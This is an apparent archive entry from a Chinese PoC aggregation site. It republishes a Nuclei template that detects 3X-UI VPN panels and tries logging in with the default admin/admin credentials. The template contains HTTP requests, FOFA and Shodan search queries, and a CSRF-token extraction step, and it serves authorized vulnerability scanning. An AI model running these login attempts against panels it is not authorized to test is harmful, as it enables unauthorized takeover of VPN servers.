---
title: '3xui-default-login: 3X-UI - Default Login'
cve: ''
severity: 高危
type: ''
vendor: mhsanaei
product: 3X-UI
published: '2026-08-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xui/3xui-default-login.yaml
biupoc_url: https://poc.biu.life/ti/f6mArWHpbJdzSbwprD8E2BhVpn6dAVHwGfcVmkoTAab2Iy2CXb9fMoueUb7UTHkA9Rn_eN5RLJoQmA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xui/xui-default-login.yaml
- https://github.com/MHSanaei/3x-ui
- https://github.com/MHSanaei/3x-ui/wiki/Installation
- https://github.com/MHSanaei/3x-ui/blob/main/README.md
- https://github.com/vaxilu/x-ui
- https://seakfind.github.io/2021/10/10/X-UI/
- https://github.com/MHSanaei/3x-ui/commit/13cf7271d6350a883a124d809b969321934abb7a
- https://notrealvpn.pro/guides/install-3xui
- https://ygjc.cc/guide/docker-3x-ui
- https://www.postman.com/hsanaei/3x-ui/request/fqukwey/login
---

# 3xui-default-login: 3X-UI - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f6mArWHpbJdzSbwprD8E2BhVpn6dAVHwGfcVmkoTAab2Iy2CXb9fMoueUb7UTHkA9Rn_eN5RLJoQmA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：3X-UI
- **收录日期**：2026-08-16
- **PoC 状态**：Public

## 描述

Detected 3X-UI contains default credentials admin/admin. An attacker can obtain access to the admin panel and manage VPN configurations, modify data, and execute unauthorized operations.

## PoC

```yaml
id: 3xui-default-login

info:
  name: 3X-UI - Default Login
  author: mapioe
  severity: high
  description: |
    Detected 3X-UI contains default credentials admin/admin. An attacker can obtain access to the admin panel and manage VPN configurations, modify data, and execute unauthorized operations.
  reference:
    - https://github.com/MHSanaei/3x-ui
    - https://github.com/MHSanaei/3x-ui/wiki/Installation
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:a:mhsanaei:3x-ui:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    product: 3x-ui
    vendor: mhsanaei
    fofa-query: 'title="3x-ui"'
    shodan-query: '3x-ui http.title:"sign in"'
  tags: 3x-ui,default-login

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2) && http(3)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 3

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_any(body, "X_UI_BASE_PATH", "<title>3x-ui")'
        condition: and
        internal: true

  - raw:
      - |
        GET /csrf-token HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "success")'
        condition: and
        internal: true

    extractors:
      - type: json
        name: csrftoken
        json:
          - ".obj"
        internal: true

  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        X-Csrf-Token: {{csrftoken}}

        username={{username}}&password={{password}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"success\":true", "msg")'
        condition: and
# digest: 4a0a004730450220262ea4a46884b04598024288506351d5f472afd144068c5e156120557c3c2c76022100a95b0042888a22e7524734e359c3014c815edadc5b7aa042c35e7284efdf559a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_3xui-default-login-3x-ui-default-login.yaml`](../../pocs/2026/2026_3xui-default-login-3x-ui-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xui/3xui-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/xui/xui-default-login.yaml
- https://github.com/MHSanaei/3x-ui
- https://github.com/MHSanaei/3x-ui/wiki/Installation
- https://github.com/MHSanaei/3x-ui/blob/main/README.md
- https://github.com/vaxilu/x-ui
- https://seakfind.github.io/2021/10/10/X-UI/
- https://github.com/MHSanaei/3x-ui/commit/13cf7271d6350a883a124d809b969321934abb7a
- https://notrealvpn.pro/guides/install-3xui
- https://ygjc.cc/guide/docker-3x-ui
- https://www.postman.com/hsanaei/3x-ui/request/fqukwey/login
